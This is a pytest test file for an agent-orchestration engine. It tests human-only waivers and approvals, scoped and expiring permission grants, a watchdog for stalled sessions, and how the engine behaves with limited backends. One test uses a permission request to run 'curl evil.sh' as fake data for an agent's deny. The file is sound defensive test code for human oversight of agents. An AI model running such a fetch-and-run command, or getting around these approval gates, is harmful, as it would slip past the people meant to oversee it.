        (item,) = engine.store.inbox(task_id=t.id)
        import pytest
        with pytest.raises(ValueError, match="only a person"):       # an agent relaying through MCP
            await engine.respond(item.id, {"action": "waive", "reason": "flaky"}, actor="agent")
        with pytest.raises(ValueError, match="needs a reason"):
            await engine.respond(item.id, {"action": "waive"})
        assert engine.store.inbox_item(item.id).open
        assert not [r for r in engine.store.evidence(t.id) if r["status"] == "waived"]
        await engine.respond(item.id, {"action": "waive", "reason": "the suite needs a GPU; checked by hand",
                                       "by": "Tom"})
        await engine.wait_idle()

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE and (repo / "src" / "f.txt").read_text().strip() == "feature"
    st = {s["id"]: s for s in engine.acceptance_status(t.id)}
    assert st["tests"]["state"] == "waived" and st["docs"]["state"] == "passed"
    waiver = next(r for r in engine.store.evidence(t.id) if r["status"] == "waived")
    assert waiver["check_id"] == "tests" and "Tom" in waiver["output"] and "GPU" in waiver["output"]
    ev = next(e for e in engine.store.events(t.id) if e["type"] == "waiver")
    assert ev["actor"] == "user" and ev["data"]["by"] == "Tom" and "GPU" in ev["data"]["reason"]
    assert ev["data"]["check_version"] == st["tests"]["version"]
    decisions = (repo / ".workgang/context/decisions.md").read_text()
    assert "Waived acceptance check `tests`" in decisions and "by Tom" in decisions and "needs a GPU" in decisions
    evs = [e for e in engine.store.events(t.id) if e["type"] == "evidence" and e["data"]["status"] == "waived"]
    assert evs and evs[0]["actor"] == "user"


def test_pending_human_check_blocks_the_merge_until_a_person_passes_it(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "tests", "command": _py("print('ok')")},
                                       {"id": "looks", "kind": "human", "description": "The page looks right"},
                                       {"id": "later", "kind": "human", "description": "nice to have",
                                        "required": False},
                                       {"id": "rev", "kind": "review", "description": "advisory"}])

    async def go():
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.MERGING
        op = engine.store.open_merge_op(t.id)
        assert op["state"] == "AWAITING_CHECKS" and op["validated_sha"]
        assert not (repo / "src" / "f.txt").exists()
        (item,) = engine.store.inbox(task_id=t.id)               # only the required human check is asked
        assert item.type == InboxType.CHECK and item.payload["check_id"] == "looks"
        assert item.payload["candidate"] == op["validated_sha"] and item.payload["op_id"] == op["id"]
        r = engine.schedule().reasons[t.id]
        assert r["rule"] == "needs_human" and r["inbox"] == [item.id]
        import pytest
        with pytest.raises(ValueError, match="only a person"):
            await engine.respond(item.id, {"verdict": "pass"}, actor="agent")
        with pytest.raises(ValueError, match="verdict"):
            await engine.respond(item.id, {"verdict": "maybe"})
        assert engine.store.inbox_item(item.id).open
        await engine.respond(item.id, {"verdict": "pass", "text": "checked on staging"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    (op,) = engine.store.merge_ops(t.id)
    order = _op_states(engine, op["id"])
    assert order[order.index("AWAITING_CHECKS") + 1] == "ROLLBACK_POINT_CREATED"   # nothing moved: no re-run
    human = next(r for r in engine.store.evidence(t.id) if r["kind"] == "human")
    assert human["status"] == "passed" and human["sha"] == op["validated_sha"] and "Test" in human["output"]
    ev = next(e for e in engine.store.events(t.id) if e["type"] == "evidence" and e["data"]["kind"] == "human")
    assert ev["actor"] == "user"
    st = {s["id"]: s["state"] for s in engine.acceptance_status(t.id)}
    assert st == {"tests": "passed", "looks": "passed", "later": "none", "rev": "none"}


def test_failed_human_check_goes_back_for_a_fix_and_is_asked_again(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox(task_id=t.id)
        await engine.respond(item.id, {"verdict": "fail", "text": "the header overlaps the logo"})
        task = engine.store.task(t.id)
        assert task.fix_attempts == 1 and "header overlaps" in task.pending_message
        assert engine.store.merge_ops(t.id)[0]["state"] == "FAILED_CHECKS"
        await engine.wait_idle()                     # the session fixes it and completes again
        assert engine.store.task(t.id).status == Status.MERGING
        (again,) = engine.store.inbox(task_id=t.id)
        assert again.id != item.id and again.payload["check_id"] == "looks"
        import pytest
        with pytest.raises(ValueError, match="needs a reason"):
            await engine.waive_check(t.id, "looks", "  ")
        with pytest.raises(ValueError, match="only a person"):
            await engine.waive_check(t.id, "looks", "trust me", actor="agent")
        await engine.waive_check(t.id, "looks", "Tom checked it on the call", by="Tom")
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    ops = engine.store.merge_ops(t.id)
    assert [o["state"] for o in ops] == ["FAILED_CHECKS", "COMPLETED"]
    order = _op_states(engine, ops[1]["id"])   # the waiver's decision-log commit moved main: validated again
    assert order[order.index("AWAITING_CHECKS") + 1] == "REBASING"
    assert [r["status"] for r in engine.store.evidence(t.id)] == ["failed", "waived"]
    assert "Tom checked it on the call" in (repo / ".workgang/context/decisions.md").read_text()


def test_waiver_survives_a_rebase_but_not_an_edit_of_the_check(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "looks", "kind": "human", "description": "v1"}])

    async def go():
        await engine.wait_idle()
        await engine.waive_check(t.id, "looks", "not needed for this change")
        await engine.wait_idle()
        import pytest
        with pytest.raises(ValueError, match="already waived"):
            await engine.waive_check(t.id, "looks", "again")

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    assert engine.acceptance_status(t.id)[0]["state"] == "waived"      # head moved by the rebase; still waived
    engine.store.update_task(t.id, acceptance=[{"id": "looks", "kind": "human", "description": "v1",
                                                "required": False}])
    assert engine.acceptance_status(t.id)[0]["state"] == "stale"       # a new version needs a new waiver


def test_cancel_while_waiting_for_a_human_check_aborts_at_once(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])

    async def go():
        await engine.wait_idle()
        await engine.task_action(t.id, "cancel")

    run(go())
    assert engine.store.task(t.id).status == Status.CANCELLED
    assert engine.store.merge_ops(t.id)[0]["state"] == "ABORTED"
    assert engine.store.inbox(task_id=t.id) == []
    assert not (repo / "src" / "f.txt").exists()


def test_waiting_for_a_human_check_survives_a_restart(engine, repo):
    from test_merge_ops import reconcile_codes, recover_and_run, restart
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])
    run(engine.wait_idle())
    (item,) = engine.store.inbox(task_id=t.id)

    e2 = recover_and_run(engine)                       # restart: the op still waits, the task stays merging
    assert e2.store.task(t.id).status == Status.MERGING
    assert e2.store.open_merge_op(t.id)["state"] == "AWAITING_CHECKS"
    assert [i.id for i in e2.store.inbox(task_id=t.id)] == [item.id]
    assert "awaiting_checks" in reconcile_codes(e2, t.id)
    assert e2.git.worktree_exists(t.id)                # not pruned as an orphan

    async def answer():
        await e2.respond(item.id, {"verdict": "pass"})
        await e2.wait_idle()

    run(answer())
    assert e2.store.task(t.id).status == Status.DONE and (repo / "src" / "f.txt").exists()

    # a verdict recorded just before a crash (item answered, merge not yet carried on) is picked up on restart
    t2 = e2.create_task(p.id, "Second", "build", "fake: write src/g.txt g\nfake: commit add g",
                        acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])
    run(e2.wait_idle())
    (item2,) = e2.store.inbox(task_id=t2.id)
    from workgang import evidence
    op = e2.store.open_merge_op(t2.id)
    task2 = e2.store.task(t2.id)
    e2.store.resolve_inbox(item2.id, {"verdict": "pass"})
    evidence.record_human(e2.store, task2, task2.acceptance[0], "passed", sha=op["validated_sha"], op_id=op["id"],
                          by="Tom")
    e3 = recover_and_run(e2)
    assert "checks_resolved" in reconcile_codes(e3, t2.id)
    assert e3.store.task(t2.id).status == Status.DONE and (repo / "src" / "g.txt").exists()

    # an answered item whose verdict was lost is asked again
    t3 = e3.create_task(p.id, "Third", "build", "fake: write src/h.txt h\nfake: commit add h",
                        acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])
    run(e3.wait_idle())
    (item3,) = e3.store.inbox(task_id=t3.id)
    e3.store.resolve_inbox(item3.id, {"verdict": "pass"})
    e4 = restart(e3)
    e4.recover()
    (item4,) = e4.store.inbox(task_id=t3.id)
    assert item4.id != item3.id and item4.payload["check_id"] == "looks"


def test_editing_away_a_pending_human_check_lets_the_merge_go_on(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write src/f.txt feature\nfake: commit add f",
                           acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])

    async def go():
        await engine.wait_idle()
        assert engine.store.open_merge_op(t.id)["state"] == "AWAITING_CHECKS"
        engine.edit_task(t.id, acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right",
                                            "required": False}])
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE


def test_human_check_in_pull_request_mode_waits_before_the_push(engine, repo, tmp_path):
    origin = tmp_path / "origin.git"
    git(tmp_path, "init", "--bare", "-b", "main", str(origin))
    git(repo, "remote", "add", "origin", str(origin))
    git(repo, "push", "-u", "origin", "main")
    engine.config.data["git"]["land"] = "pr"
    engine.github = gh = FakeGitHub()
    p = plan_of(engine)
    t = engine.create_task(p.id, "Feature", "build", "fake: write feat.txt v1\nfake: commit feat",
                           acceptance=[{"id": "looks", "kind": "human", "description": "The page looks right"}])

    async def go():
        await engine.wait_idle()
        op = engine.store.open_merge_op(t.id)
        assert op["state"] == "AWAITING_CHECKS" and not gh.created
        (item,) = engine.store.inbox(task_id=t.id)
        await engine.respond(item.id, {"verdict": "pass"})
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.PR_OPEN
        order = _op_states(engine, op["id"])
        assert order[order.index("AWAITING_CHECKS") + 1] == "PUSHING"

    run(go())


# ==== permission grants (T31) ====================================================================
def test_one_time_permission_is_spent_by_its_first_use(engine):
    import pytest
    p = plan_of(engine)
    t = engine.create_task(p.id, "Clean", "build", "fake: permission make clean\nfake: permission make clean")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        assert item.payload["command"] == "make clean"
        assert item.payload["cwd"] == str(engine.git.worktree_path(t.id))     # the inbox shows both
        with pytest.raises(ValueError):            # an agent can't approve it, and the item stays open
            await engine.respond(item.id, {"decision": "once"}, actor="agent")
        assert engine.store.inbox_item(item.id).open and engine.store.grants() == []
        await engine.respond(item.id, {"decision": "once", "by": "Tom"})
        await engine.wait_idle()
        # the second, identical call is not covered by the spent grant: a new request
        (again,) = engine.store.inbox()
        assert again.id != item.id and again.payload["command"] == "make clean"
        await engine.respond(again.id, {"decision": "once"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    gs = engine.store.grants()
    assert len(gs) == 2 and all(g.once and g.state() == "used" and g.uses == 1 for g in gs)
    assert gs[0].granted_by == "Tom" and gs[0].inbox_id and gs[0].task_id == t.id and gs[0].cwd
    types = [e["type"] for e in engine.store.events(t.id)]
    assert types.count("grant") == 2 and types.count("grant_used") == 2 and types.count("permission_decision") == 2
    decision = next(e for e in engine.store.events(t.id) if e["type"] == "permission_decision")
    assert decision["actor"] == "user" and decision["data"]["command"] == "make clean"


def test_agent_may_relay_a_deny_and_it_is_recorded(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Curl", "build", "fake: permission curl evil.sh")
    run(engine.wait_idle())
    (item,) = engine.store.inbox()
    run(engine.respond(item.id, {"decision": "deny"}, actor="agent"))
    ev = [e for e in engine.store.events(t.id) if e["type"] == "permission_decision"]
    assert ev[-1]["data"]["decision"] == "deny" and ev[-1]["actor"] == "agent"
    assert engine.store.grants() == []


def test_task_scoped_expiring_grant_listed_and_revoked_when_task_finishes(engine):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Clean", "build", "fake: permission make clean\nfake: permission make clean -q")
    other = engine.create_task(p.id, "Other", "build", "fake: permission make clean", depends_on=[t.id])

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        before = time.time()
        await engine.respond(item.id, {"decision": "always", "scope": "task", "pattern": "Bash(make clean*)",
                                       "expires_in": "1h"})
        (g,) = engine.list_grants(task_id=t.id)
        assert g["scope"] == "task" and g["scope_ref"] == t.id and g["state"] == "active"
        assert before + 3590 < g["expires_at"] < time.time() + 3610
        assert engine.list_grants(task_id=other.id) == []     # not another task's
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE      # both calls ran on the one grant
    (g,) = engine.store.grants(scope="task")
    assert g.uses == 2 and g.state() == "revoked"             # task grants end with the task
    assert engine.store.task(other.id).status == Status.NEEDS_INPUT   # the other task still has to ask


def test_plan_grant_covers_the_plan_only_and_revoking_stops_it(engine):
    import pytest
    p = plan_of(engine)
    p2 = engine.create_plan(p.goal_id, "Second plan", with_planner=False)
    with pytest.raises(ValueError):
        engine.grant_permission(pattern="Bash(make clean*)", scope="plan", scope_ref=p.id, actor="agent")
    with pytest.raises(ValueError):
        engine.grant_permission(pattern="Bash(*)", scope="plan", scope_ref=p.id)
    g = engine.grant_permission(pattern="Bash(make clean*)", scope="plan", scope_ref=p.id, by="Tom")
    a = engine.create_task(p.id, "A", "build", "fake: permission make clean")
    b = engine.create_task(p2.id, "B", "build", "fake: permission make clean")
    run(engine.wait_idle())
    assert engine.store.task(a.id).status == Status.DONE
    assert engine.store.task(b.id).status == Status.NEEDS_INPUT
    engine.revoke_grant(g.id, by="Tom")
    c = engine.create_task(p.id, "C", "build", "fake: permission make clean")
    run(engine.wait_idle())
    assert engine.store.task(c.id).status == Status.NEEDS_INPUT
    revoked = [e for e in engine.store.events(a.id) if e["type"] == "grant_used"]
    assert revoked and revoked[0]["data"]["grant_id"] == g.id
    assert engine.list_grants(include_inactive=True)[0]["state"] == "revoked"


def test_expired_project_grant_does_not_match(engine):
    from workgang.permissions import Grant
    p = plan_of(engine)
    engine.store.insert_grant(Grant(scope="project", tool="Bash", pattern="Bash(make clean*)",
                                    expires_at=time.time() - 1))
    t = engine.create_task(p.id, "Clean", "build", "fake: permission make clean")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.NEEDS_INPUT
    assert engine.granted_patterns() == {}


def test_plan_with_lint_errors_needs_an_explicit_override_to_approve(engine):
    """T21: lint findings go on the plan review item; errors block approval until a person overrides, logged."""
    g = engine.create_goal("Lint me")
    planner = [t for t in engine.store.tasks() if t.kind == Kind.PLAN][0]
    proposal = [{"key": "a", "title": "Unbounded", "kind": "build"},
                {"key": "b", "title": "Vendor key", "kind": "external", "owner": "Tom",
                 "done_when": "the key is in the vault"}]
    engine.store.update_task(planner.id, body=f"fake: propose {json.dumps(proposal)}\n"
                                              f"fake: review .workgang/reviews/{planner.id}.md")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        lint = item.payload["lint"]
        drafts = {t.title: t for t in engine.store.tasks() if t.status == Status.DRAFT}
        a, b = drafts["Unbounded"].id, drafts["Vendor key"].id
        assert "Owner: Tom" in drafts["Vendor key"].body and "Done when: the key" in drafts["Vendor key"].body
        assert not lint["ok"] and lint["errors"] == 2
        assert {(f["rule"], f["task"]) for f in lint["findings"] if f["severity"] == "error"} == {
            ("acceptance.missing", a), ("scope.missing", a)}
        assert engine.task_detail(planner.id)["lint"]["errors"] == 2
        # plain approval is refused and changes nothing
        with pytest.raises(ValueError, match="lint error"):
            await engine.respond(item.id, {"verdict": "approve"})
        assert engine.store.inbox_item(item.id).open
        assert engine.store.task(a).status == Status.DRAFT and engine.store.task(planner.id).status == Status.NEEDS_INPUT
        # an agent relaying through MCP can't override
        with pytest.raises(ValueError, match="only a person"):
            await engine.respond(item.id, {"verdict": "approve", "override": True}, actor="agent")
        # a person's explicit override goes through and is logged
        await engine.respond(item.id, {"verdict": "approve", "override": True, "override_reason": "spike, tidy later"})
        assert engine.store.task(a).status != Status.DRAFT and engine.store.task(b).status != Status.DRAFT
        return a

    a = run(go())
    (ev,) = [e for e in engine.store.events(planner.id) if e["type"] == "plan_lint_override"]
    assert ev["actor"] == "user" and "spike, tidy later" in ev["reason"]
    assert {f["rule"] for f in ev["data"]["errors"]} == {"acceptance.missing", "scope.missing"}
    decisions = (engine.repo / ".workgang/context/decisions.md").read_text(encoding="utf-8")
    assert "lint override" in decisions and "spike, tidy later" in decisions
    assert engine.store.task(a).status != Status.DRAFT and g.id


def test_clean_plan_approves_without_override_and_changes_are_never_blocked(engine):
    p = plan_of(engine)
    good = [{"key": "a", "title": "Tidy", "kind": "build", "scope": ["fake/**"],
             "acceptance": [{"id": "ok", "kind": "human", "description": "looks right"}]}]
    bad = [{"key": "a", "title": "Tidy", "kind": "build"}]
    planner = engine.create_task(p.id, "Plan", "plan", f"fake: propose {json.dumps(bad)}\n"
                                 "fake: review .workgang/reviews/plan.md\n"
                                 f"fake: propose {json.dumps(good)}\nfake: review .workgang/reviews/plan.md")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        assert item.payload["lint"]["errors"] == 2
        await engine.respond(item.id, {"verdict": "changes", "text": "add a scope and checks"})
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        assert item.payload["lint"]["ok"] and item.payload["lint"]["warnings"] == 1   # no command check
        await engine.respond(item.id, {"verdict": "approve"})

    run(go())
    assert not [e for e in engine.store.events(planner.id) if e["type"] == "plan_lint_override"]
    assert all(t.status != Status.DRAFT for t in engine.store.tasks())


# ---- the agent backend protocol (T39) ----------------------------------------------------------------
def _session_events(engine, task_id):
    return [e for e in engine.store.events(task_id) if e["actor"] == "backend"]


def test_backend_events_are_recorded_with_session_and_run_ids(engine, repo):
    p = plan_of(engine)
    t = engine.create_task(p.id, "Build", "build", "fake: write a.txt hi\nfake: commit add a")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    evs = _session_events(engine, t.id)
    lifecycle = [e["data"]["event"] for e in evs if e["type"] == "session"]
    assert lifecycle[0] == "started" and lifecycle[-1] == "completed"
    assert [x for x in lifecycle if x in ("completed", "failed", "interrupted")] == ["completed"]
    done = next(e for e in evs if e["type"] == "session" and e["data"]["event"] == "completed")
    assert done["data"]["signal"] == "complete" and done["session_id"] == f"fake-{t.id}-0"
    (r,) = engine.store.runs(task_id=t.id)
    assert done["run_id"] == r["id"] and r["result"] == "completed"
    assert {"assistant", "tool_use"} <= {e["type"] for e in evs}       # transcript keeps its type names


def test_watchdog_stops_a_stalled_session(engine, repo):
    engine.config.data["limits"]["stall_timeout_min"] = 0.005      # 0.3 s
    p = plan_of(engine)
    t = engine.create_task(p.id, "Hang", "build", "fake: sleep 30")
    run(engine.wait_idle())
    task = engine.store.task(t.id)
    assert task.status == Status.ERROR and "stalled" in task.error
    ended = [e["data"] for e in _session_events(engine, t.id) if e["type"] == "session"
             and e["data"]["event"] == "interrupted"]
    assert ended and ended[-1]["by"] == "watchdog"


def test_takeover_records_the_interruption(engine, repo):
    import asyncio
    p = plan_of(engine)
    t = engine.create_task(p.id, "Slow", "build", "fake: sleep 5")

    async def go():
        await _until_running(engine, t.id)
        await engine.takeover_start(t.id)
    run(go())
    ended = [e["data"] for e in _session_events(engine, t.id) if e["type"] == "session"
             and e["data"]["event"] == "interrupted"]
    assert ended == [{"event": "interrupted", "reason": "stopped", "by": "takeover"}]
    assert t.id not in engine.sessions


def test_agents_default_names_the_default_backend(repo, tmp_path):
    from workgang.runner import default_backend_name
    from workgang.runner.fake import FakeBackend
    (repo / ".workgang").mkdir()
    (repo / ".workgang" / "config.toml").write_text('[agents]\ndefault = "fake"\n')
    e = Engine(repo)
    assert isinstance(e.runner, FakeBackend) and default_backend_name(e.config) == "fake"
    assert e.snapshot()["config"]["agents"] == [] and e.snapshot()["config"]["runner"] == "fake"
    assert e.auth_problem() is None


def test_cli_agent_messages_wait_for_the_next_run(engine, repo):
    import sys
    engine.config.data["agents"] = {"py": {"type": "cli", "command": [
        sys.executable, "-c", "import time; time.sleep(1.5); print('WORKGANG-RESULT: done'); print('ok')"]}}
    p = plan_of(engine)
    t = engine.create_task(p.id, "Via CLI", "build", agent="py")

    async def go():
        await _until_running(engine, t.id)
        got = engine.send_message(t.id, "use tabs")
        await engine.wait_idle()
        return got
    assert run(go()) == "queued"
    assert any("use tabs" in m for m in engine.store.get_setting(f"mail:{t.id}", []))


# ---- backend capabilities (T40): the engine degrades as documented --------------------------------
def _caps(**kw):
    from workgang.runner import Capabilities
    from workgang.runner.fake import FAKE_CAPABILITIES
    return Capabilities.from_dict(kw, FAKE_CAPABILITIES)


def test_backend_without_resume_live_questions_or_model_degrades(engine, monkeypatch):
    from workgang.runner.fake import FakeBackend
    engine.runner = FakeBackend(_caps(resume=False, summarise=False, live_messages="none", live_questions=False,
                                      model_selection=False, efforts=[]))
    engine.config.data.setdefault("models", {})["efforts"] = {"grill": "high"}

    async def no_live_window(*a, **kw):
        raise AssertionError("a backend without live questions got a live window")

    monkeypatch.setattr(engine, "_ask_live", no_live_window)
    p = plan_of(engine)
    t = engine.create_task(p.id, "Pick a database", "grill", "fake: ask Which database?", model="haiku")

    async def go():
        await engine.wait_idle()
        assert engine.store.task(t.id).status == Status.NEEDS_INPUT
        (item,) = engine.store.inbox()
        assert item.type == InboxType.QUESTION and not item.payload.get("live")
        (limit,) = item.payload["limitations"]      # T41: only the capability it lacks is explained
        assert "`live_questions` is off" in limit and "next run" in limit
        assert engine.send_message(t.id, "use the cheap one") is not None   # not running: kept for the next run
        await engine.respond(item.id, {"answers": {"q1": "SQLite"}})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    calls = [c for c in engine.runner.calls if c["task"] == t.id]
    assert len(calls) == 2
    assert all(c["model"] == "" and c["effort"] == "" for c in calls)   # no model selection, effort ignored
    # no resume: the second run is a fresh start with the full briefing plus what happened since
    assert "Pick a database" in calls[1]["message"] and "SQLite" in calls[1]["message"]
    starts = [e["data"] for e in engine.store.events(t.id) if e["type"] == "run_start"]
    assert [s["resume"] for s in starts] == [False, False]


def test_message_to_a_running_backend_without_live_messages_waits_for_the_next_run(engine):
    import asyncio

    from workgang.runner.fake import FakeBackend
    engine.runner = FakeBackend(_caps(live_messages="none"))
    p = plan_of(engine)
    t = engine.create_task(p.id, "Slow", "build", "fake: sleep 0.3\nfake: ask Go on?\nfake: mail got.txt")

    async def go():
        await engine.tick()
        while engine.sessions.get(t.id) is None:
            await asyncio.sleep(0.01)
        engine.send_message(t.id, "please also update the docs")
        await engine.wait_idle()
        assert engine.runner.mail.get(t.id) is None                # never delivered live
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"answers": {"q1": "yes"}})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(t.id).status == Status.DONE
    resumed = [c for c in engine.runner.calls if c["task"] == t.id][-1]
    assert "please also update the docs" in resumed["message"]


def test_handoff_without_summaries_uses_the_git_log_without_a_run(engine):
    from workgang.runner.fake import FakeBackend
    engine.runner = FakeBackend(_caps(summarise=False))
    p = plan_of(engine)
    t = engine.create_task(p.id, "Big", "build", "fake: context 200000\nfake: ask Which way?")

    async def go():
        await engine.wait_idle()
        (item,) = engine.store.inbox()
        await engine.respond(item.id, {"answers": {"q1": "left"}})
        await engine.wait_idle()

    run(go())
    task = engine.store.task(t.id)
    assert task.status == Status.DONE and task.handoffs == 1
    assert engine.runner.summaries == 0
    assert not [r for r in engine.store.runs(task_id=t.id) if r["kind"] == "handoff"]
    starts = [e["data"] for e in engine.store.events(t.id) if e["type"] == "run_start"]
    assert starts[-1].get("handoff") and "couldn't write a handoff" in starts[-1]["message"]


def test_no_context_handoff_for_a_backend_that_reports_no_context(engine):
    from workgang.runner.fake import FakeBackend
    p = plan_of(engine)
    t = engine.create_task(p.id, "Big", "build")
    engine.store.update_task(t.id, session_id="s1", pending_message="go on", context_tokens=500_000)
    engine.config.data.setdefault("context", {})["handoff_context_tokens"] = 1000
    assert "context reached" in engine.handoff_reason(engine.store.task(t.id))
    engine.runner = FakeBackend(_caps(usage=["cost", "turns"]))
    assert engine.handoff_reason(engine.store.task(t.id)) is None


def test_unknown_cost_backend_is_refused_unattended_with_a_cap_and_warned_once_attended(engine):
    from workgang.runner.fake import FakeBackend
    engine.runner = FakeBackend(_caps(usage=["turns"], budget_enforcement="none"))
    engine.config.data.setdefault("limits", {})["task_budget_usd"] = 5.0
    p = plan_of(engine)
    a = engine.create_task(p.id, "A", "build")
    b = engine.create_task(p.id, "B", "build", depends_on=[a.id])
    engine.set_mode(Mode.UNATTENDED)
    engine.refresh()
    r = engine.schedule().reasons[a.id]
    assert r["rule"] == "backend_unsupported" and "reports no cost" in r["text"]
    assert r["detail"]["capability"] == "usage.cost"
    run(engine.wait_idle())
    assert engine.store.task(a.id).status == Status.READY
    engine.config.data["limits"]["task_budget_usd"] = 0          # no dollar cap: unattended may run it
    assert engine.schedule().reasons[a.id]["rule"] == "starting"
    engine.config.data["limits"]["task_budget_usd"] = 5.0
    engine.set_mode(Mode.ATTENDED)
    run(engine.wait_idle())
    assert engine.store.task(a.id).status == Status.DONE and engine.store.task(b.id).status == Status.DONE
    warnings = [e for tid in (a.id, b.id) for e in engine.store.events(tid)
                if e["type"] == "warning" and "reports no cost" in e["data"].get("text", "")]
    assert len(warnings) == 1


def test_reviewer_agent_must_be_able_to_review(engine, repo):
    from workgang.config import Config
    _reload(engine, repo, '[agents.lite]\ntype = "fake"\ncapabilities = { reviewer = false }\n'
                          '[agents.rev]\ntype = "fake"\n')
    cfg = Config.load(repo)
    cfg.data["gate"].update(reviewer=True, reviewer_agent="lite")
    with pytest.raises(ValueError, match="can't review"):
        Engine(repo, runner=FakeRunner(), config=cfg)
    cfg.data["gate"]["reviewer_agent"] = "nobody"
    with pytest.raises(ValueError):
        Engine(repo, runner=FakeRunner(), config=cfg)
    # the named agent reviews, not the default one
    engine.config.data["gate"].update(reviewer=True, reviewer_agent="rev")
    p = plan_of(engine)
    t = engine.create_task(p.id, "Build", "build", "fake: reviewer changes add a test\nfake: reviewer approve")
    run(engine.wait_idle())
    assert engine.store.task(t.id).status == Status.DONE
    assert not [c for c in engine.runner.calls if c["role"] == "reviewer"]
    assert len([c for c in engine.reviewer_backend().calls if c["role"] == "reviewer"]) == 2


def test_effort_the_agent_does_not_accept_is_refused(engine, repo):
    _reload(engine, repo, '[agents.lite]\ntype = "fake"\ncapabilities = { efforts = [] }\n'
                          '[agents.lowonly]\ntype = "fake"\ncapabilities = { efforts = ["low"] }\n')
    p = plan_of(engine)
    with pytest.raises(ValueError, match="ignores effort"):
        engine.create_task(p.id, "x", "build", agent="lite", effort="high")
    t = engine.create_task(p.id, "x", "build", agent="lowonly", effort="low")
    with pytest.raises(ValueError, match="accepts effort low"):
        engine.edit_task(t.id, effort="max")
    assert engine.create_task(p.id, "y", "build", effort="max").effort == "max"   # the default agent takes it


def test_contract_readiness_and_approved_change_flags_consumers(engine, repo):
    """T26: a consumer starts when the contract it consumes is on main (published early), not when its producer
    finishes; changing that contract afterwards goes to the inbox and, once approved, flags the consumer."""
    p = plan_of(engine)
    prod = engine.create_task(p.id, "API", "build", "fake: write api/users.md GET /users v1\nfake: ask Finish?\n"
                              "fake: write api/users.md GET /users v2\nfake: commit v2", scope=["api/**"],
                              produces=["api/users.md"])
    cons = engine.create_task(p.id, "Client", "build", "fake: write src/client.txt uses v1\nfake: commit client",
                              scope=["src/**"], consumes=["api/users.md"])
    assert engine.store.task(cons.id).depends_on == []   # the edge is implicit

    async def go():
        await engine.wait_idle()
        assert engine.store.task(prod.id).status == Status.NEEDS_INPUT
        assert engine.store.task(cons.id).status == Status.BLOCKED
        reason = engine.schedule_reason(cons.id)
        assert reason["detail"]["contracts"] == ["api/users.md"] and prod.id in reason["tasks"]
        assert "not on main yet" in reason["text"]
        out = await engine.publish_contract(prod.id)
        assert out["changed"] == ["api/users.md"]
        assert (repo / "api" / "users.md").read_text().strip() == "GET /users v1"
        engine.poke()
        await engine.wait_idle()
        # the consumer ran and landed while the producer still waits on its question
        assert engine.store.task(cons.id).status == Status.DONE
        assert engine.store.task(prod.id).status == Status.NEEDS_INPUT
        v1 = git(repo, "rev-parse", "main:api/users.md")
        assert engine.store.get_setting(f"contract_pins:{cons.id}") == {"api/users.md": v1}
        (q,) = engine.store.inbox(task_id=prod.id)
        await engine.respond(q.id, {"answers": {"q1": "yes"}})
        await engine.wait_idle()
        # the producer changed the published contract: a person decides, naming the affected consumer
        assert engine.store.task(prod.id).status == Status.NEEDS_INPUT
        (item,) = engine.store.inbox(task_id=prod.id)
        assert item.type == InboxType.REVIEW and item.payload["kind"] == "contract_change"
        assert item.payload["consumers"] == [cons.id] and item.payload["path"] == "api/users.md"
        assert (repo / "api" / "users.md").read_text().strip() == "GET /users v1"   # nothing landed yet
        with pytest.raises(ValueError, match="only a person"):
            await engine.respond(item.id, {"verdict": "approve"}, actor="agent")
        await engine.respond(item.id, {"verdict": "approve", "text": "v2 is fine"})
        await engine.wait_idle()

    run(go())
    assert engine.store.task(prod.id).status == Status.DONE
    assert (repo / "api" / "users.md").read_text().strip() == "GET /users v2"
    flags = [e for e in engine.store.events(cons.id) if e["type"] == "warning"
             and e["data"].get("contract_stale") == ["api/users.md"]]
    assert len(flags) == 1 and flags[0]["data"]["by"] == prod.id
    report = engine.task_detail(cons.id)["contracts"]
    assert report["consumes"][0]["stale"] is True
    assert "Approved a change to the published contract `api/users.md`" in \
        (repo / ".workgang/context/decisions.md").read_text()


# ---- integration candidates (T19) ----------------------------------------------------------------
